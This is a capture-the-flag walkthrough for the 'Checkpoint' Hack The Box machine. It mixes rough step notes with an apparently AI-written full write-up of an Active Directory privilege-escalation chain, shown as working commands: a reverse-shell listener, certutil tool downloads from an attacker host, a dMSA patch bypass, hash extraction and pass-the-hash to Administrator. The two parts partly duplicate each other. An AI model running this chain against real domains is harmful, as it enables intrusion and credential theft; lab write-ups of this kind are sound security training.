- Step 1: Identify a user object that alex.turner had permission to modify restore a deleted user account.
```

```
- Step 2: Re-active the old user in the Deleted Users Active Directory Recycle bin (mark.davies)
```
bloodyAD -u alex.turner -p 'Checkpoint2024!' \
  -d checkpoint.htb \                              
  --host DC01.checkpoint.htb \ 
  set restore 'S-1-5-21-3129162710-3498938529-1807524340-1102' \
  --newParent 'OU=Employees,DC=checkpoint,DC=htb'

```
- Step 3: Through re-used credentials from the alex.davies account (same credentials as the alex.turner account) upload a malicious .vsix file to the DevDrop smb share.
```
smbclient //DC01.checkpoint.htb/DevDrop \     
  -U 'checkpoint.htb/mark.davies%Checkpoint2024!' \
  -c 'put dev-utils-1.0.0.vsix'

```
- Step 4: From your listener (nc -lvnp 4444) catch a reverse shell as ryan.brooks.

- Step 5: Identify that ryan.brooks has createchild in the dMSAholder OU and generic write permission on svc_deploy.
```

```
- Step 6: Upload Rubeus.exe / SharpSuccessor.exe to the /tmp/ directory.
```
certutil -urlcache -f http://<ATTACKER_IP>:<PORT>/Rubeus.exe Rubeus.exe
certutil -urlcache -f http://<ATTACKER_IP>:<PORT>/SharpSuccessor.exe SharpSuccessor.exe
```
- Step 7: Run BadSuccessor attack to set the link from "attacker_dMSA" to svc_deploy.
```
.\SharpSuccessor.exe add /impersonate:svc_deploy /path:"OU=DMSAHolder,DC=checkpoint,DC=htb" /account:ryan.brooks /name:attacker_dMSA
```
- Step 8: The Windows 2025 August patch now requires the msDS-Supersede account privilege on the account you're trying to impersonate to your dMSA account.
```


***

```
Checkpoint HTB – Full Attack Chain Write-Up
Overview
This write‑up documents a complete privilege escalation chain on a Windows Server 2025 Domain Controller. The attack abuses delegated Managed Service Accounts (dMSA) – first via a BetterSuccessor attack (bypassing the August 2025 patch), then pivoting to a memory dump to extract the Administrator's NTLM hash and finally obtaining the flag.

Note: All IP addresses, ports and credentials are placeholders. Replace them with your actual environment values.

Step 1 – Identify a user object with restore permissions
Initial enumeration showed that alex.turner has the Re‑animate permission on deleted objects in the Active Directory Recycle Bin.

Step 2 – Restore the deleted mark.davies account
We restored the deleted user mark.davies using bloodyAD. The user object's SID was S-1-5-21-...-1102, and we moved it back to the OU=Employees container.

bash
bloodyAD -u alex.turner -p 'Checkpoint2024!' \
  -d checkpoint.htb \
  --host DC01.checkpoint.htb \
  set restore 'S-1-5-21-3129162710-3498938529-1807524340-1102' \
  --newParent 'OU=Employees,DC=checkpoint,DC=htb'
Step 3 – Upload a malicious VSIX file via SMB
mark.davies reused the same credentials as alex.turner (Checkpoint2024!). We used smbclient to upload a crafted .vsix file to the DevDrop share, which triggered a reverse shell.

bash
smbclient //DC01.checkpoint.htb/DevDrop \
  -U 'checkpoint.htb/mark.davies%Checkpoint2024!' \
  -c 'put dev-utils-1.0.0.vsix'
Step 4 – Catch a reverse shell as ryan.brooks
The malicious VSIX executed when opened by a developer, giving us a shell as ryan.brooks.

bash
nc -lvnp 4444
Step 5 – Enumerate permissions
We discovered that ryan.brooks has:

CreateChild rights on the DMSAHolder OU

GenericWrite permission on the svc_deploy user object

Step 6 – Upload tools to the target
We used certutil to download Rubeus and SharpSuccessor from our attacker machine.

powershell
certutil -urlcache -f http://<ATTACKER_IP>:<PORT>/Rubeus.exe Rubeus.exe
certutil -urlcache -f http://<ATTACKER_IP>:<PORT>/SharpSuccessor.exe SharpSuccessor.exe
Step 7 – Create the malicious dMSA
We used SharpSuccessor to create a dMSA (attacker_dMSA) linked to svc_deploy. This set the forward link and assigned msDS-DelegatedMSAState = 2.

powershell
.\SharpSuccessor.exe add /impersonate:svc_deploy /path:"OU=DMSAHolder,DC=checkpoint,DC=htb" /account:ryan.brooks /name:attacker_dMSA
Step 8 – The August 2025 patch requires mutual pairing
The Windows Server 2025 August patch enforces a bidirectional link. The dMSA alone is not enough – we must also set reverse attributes on the target account svc_deploy.

Step 9 – Obtain a TGT for ryan.brooks
Because the Windows shell lacked the necessary integrity level for LDAP edits, we used Rubeus to extract a TGT via tgtdeleg.

powershell
.\Rubeus.exe tgtdeleg /nowrap
Step 10 – Export TGT to Kali and set up Kerberos authentication
We copied the base64 TGT to our Kali machine, converted it to .ccache, and set the environment variable.

bash
echo '<TGT_BASE64>' | base64 -d > ryan.kirbi
impacket-ticketConverter ryan.kirbi ryan.ccache
export KRB5CCNAME=$(pwd)/ryan.ccache
We also synchronised the clock with the Domain Controller to avoid KRB_AP_ERR_SKEW.

bash
sudo ntpdate 10.129.17.27
date
Step 11 – Add the reverse link using ldapmodify with GSSAPI
Using the Kerberos ticket, we performed an LDAP modify operation to set the reverse link and state on svc_deploy.

bash
ldapmodify -H ldap://DC01.checkpoint.htb -Y GSSAPI -v << 'EOF'
dn: CN=svc_deploy,OU=ServiceAccounts,DC=checkpoint,DC=htb
changetype: modify
add: msDS-SupersededManagedAccountLink
msDS-SupersededManagedAccountLink: CN=attacker_dMSA,OU=DMSAHolder,DC=checkpoint,DC=htb
-
add: msDS-SupersededServiceAccountState
msDS-SupersededServiceAccountState: 2
EOF
Step 12 – Extract svc_deploy's NT hash with getST.py
The getST.py script from Impacket now supports dMSA. Using the -dmsa -self -impersonate flags, we obtained a ticket that contained the previous keys of attacker_dMSA, which are actually the NT hash of svc_deploy.

bash
python3 getST.py -k -no-pass -dc-ip 10.129.17.27 -dmsa -self \
  -impersonate 'attacker_dMSA$' \
  checkpoint.htb/ryan.brooks
The output included:

text
[*] Previous keys:
[*] EncryptionTypes.rc4_hmac:e16081eb077aca74bdbf8af12af43ac9
Step 13 – Verify the hash with nxc
We tested the extracted hash against SMB and confirmed valid authentication for svc_deploy.

bash
nxc smb 10.129.17.27 -u svc_deploy -H e16081eb077aca74bdbf8af12af43ac9
SMB         10.129.17.27    445    DC01             [+] checkpoint.htb\svc_deploy:e16081eb077aca74bdbf8af12af43ac9
The hash also granted access to the VMBackups share.

Step 14 – Download a memory dump from the share
Using impacket-smbclient, we navigated to the VMBackups share and downloaded the .vmem memory dump (2.1 GB). This file contained the LSASS process memory of the Domain Controller.

bash
impacket-smbclient -hashes :e16081eb077aca74bdbf8af12af43ac9 checkpoint/svc_deploy@10.129.17.27
use VMBackups
cd NightlyBackup_2024-11-01
cd memory forensics
get Windows\ Server\ 2019-Snapshot1.vmem
Step 15 – Extract Administrator hash with Volatility3
We ran Volatility3 on the memory dump to extract NTLM hashes. The windows.hashdump plugin returned the Administrator hash.

bash
vol -f 'Windows Server 2019-Snapshot1.vmem' windows.info
vol -f 'Windows Server 2019-Snapshot1.vmem' windows.hashdump
Output:

text
Administrator   500     aad3b435b51404eeaad3b435b51404ee        f29e9c014295b9b32139b09a2790be3b
Step 16 – Pass‑the‑Hash to the Domain Controller
We used Impacket's psexec with the Administrator hash to gain a SYSTEM shell on the DC.

bash
impacket-psexec -hashes :f29e9c014295b9b32139b09a2790be3b checkpoint/Administrator@10.129.17.27
Step 17 – Locate and read the final flag
The flag was stored on max.palmer's Desktop with restrictive permissions. We took ownership, granted SYSTEM read access, and displayed it.

cmd
takeown /F "C:\Users\max.palmer\Desktop\root.txt"
icacls "C:\Users\max.palmer\Desktop\root.txt" /grant SYSTEM:F
type "C:\Users\max.palmer\Desktop\root.txt"
Flag: <REDACTED>

Conclusion
This attack chain demonstrates how a low‑privileged user with CreateChild on an OU and GenericWrite on a target account can:

Bypass the August 2025 dMSA patch by completing the mutual pairing (BetterSuccessor)

Extract the target user's NTLM hash via Kerberos

Pivot to a memory dump to obtain the Domain Administrator hash

Achieve full domain compromise and retrieve the final flag

All tools used (bloodyAD, Impacket, Rubeus, SharpSuccessor, Volatility3) are open‑source and readily available.

Let me know if you need any adjustments or if you want to add a section about detecting this attack.
```
```
- Step 9: Get a TGT deleg for ryan.brooks as the Windows shell does not have the proper priority (medium) to LDAP edit svc_deploy.
```
.\Rubeus.exe tgtdeleg /nowrap
```

- Step 10: Export that TGT to your attacker machine and load into memory.
```
echo '<TGT_HASH>' | base64 -d > <USER>.kirbi
                                                                                                                                             
impacket-ticketConverter <USER>.kirbi <USER>.ccache
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] converting kirbi to ccache...
[+] done
                                                                                                                                             
┌──(ldap_env)─(kali㉿kali)-[~/HTB/Boxes/Checkpoint/evil-ext]
└─$ export KRB5CCNAME=$(pwd)/ryan.ccache

                                                                                                                                             
┌──(ldap_env)─(kali㉿kali)-[~/HTB/Boxes/Checkpoint/evil-ext]
└─$ sudo ntpdate 10.129.17.27
2026-06-17 20:14:22.520384 (-0400) +314.464076 +/- 0.031459 10.129.17.27 s1 no-leap
CLOCK: time stepped by 314.464076
                                                                                                                                             
┌──(ldap_env)─(kali㉿kali)-[~/HTB/Boxes/Checkpoint/evil-ext]
└─$ date
Wed Jun 17 08:14:34 PM EDT 2026
```

- Step 11: Edit the "msDS-SupersededManagedAccountLink" "msDS-SupersededServiceAccountState" for the svc_deploy using kerberos + GSSAPI authentication.
```
ldapmodify -H ldap://DC01.checkpoint.htb -Y GSSAPI -v << 'EOF'
dn: CN=svc_deploy,OU=ServiceAccounts,DC=checkpoint,DC=htb
changetype: modify
add: msDS-SupersededManagedAccountLink
msDS-SupersededManagedAccountLink: CN=<dSMA_NAME>$,OU=DMSAHolder,DC=checkpoint,DC=htb
-
add: msDS-SupersededServiceAccountState
msDS-SupersededServiceAccountState: 2
EOF
```

- Step 12: Run the getST.py command to get the "previous keys" for attacker_dMSA, which would be the NT Hash for svc_deploy.
```
python3 getST.py -k -no-pass -dc-ip <DOMAIN-IP> -dmsa -self \
  -impersonate '<dSMA_NAME>$' \
  checkpoint.htb/<USER_ACCOUNT>
```

- Step 13: Use that newly acquired NThash to check access to the smb share, noting new access to the VMBackups share.
```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Impersonating <dSMA_NAME>$
[*] Requesting S4U2self
[*] Current keys:
[*] EncryptionTypes.aes256_cts_hmac_sha1_96:<HASH>
[*] EncryptionTypes.aes128_cts_hmac_sha1_96:<HASH>
[*] EncryptionTypes.rc4_hmac:<HASH>
[*] Previous keys:
[*] EncryptionTypes.rc4_hmac:<SVC_DEPLOY HASH>
[*] Saving ticket in <dSMA_NAME>$@krbtgt_CHECKPOINT.HTB@CHECKPOINT.HTB.ccache

nxc smb <DOMAIN-IP> -u svc_deploy -H <SVC_DEPLOY HASH>
SMB         <DOMAIN-IP>   445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:checkpoint.htb) (signing:True) (SMBv1:None)                                                                                                                          
SMB         <DOMAIN-IP>    445    DC01             [+] checkpoint.htb\svc_deploy:<SVC_DEPLOY HASH>

```
- Step 14: Identify the disk image within this share, and download it to your local machine.
```
impacket-smbclient -hashes :e16081eb077aca74bdbf8af12af43ac9 checkpoint/svc_deploy@10.129.17.27
use VMBackups
cd NightlyBackup_2024-11-01
cd memory forensics
get Windows Server 2019-Snapshot1.vmem
```
- Step 15:


vol -f Windows\ Server\ 2019-Snapshot1.vmem windows.info

vol -f 'Windows Server 2019-Snapshot1.vmem' windows.hashdump

impacket-psexec -hashes :f29e9c014295b9b32139b09a2790be3b checkpoint/Administrator@10.129.17.27


icacls "C:\Users\max.palmer\Desktop\root.txt" /grant SYSTEM:F
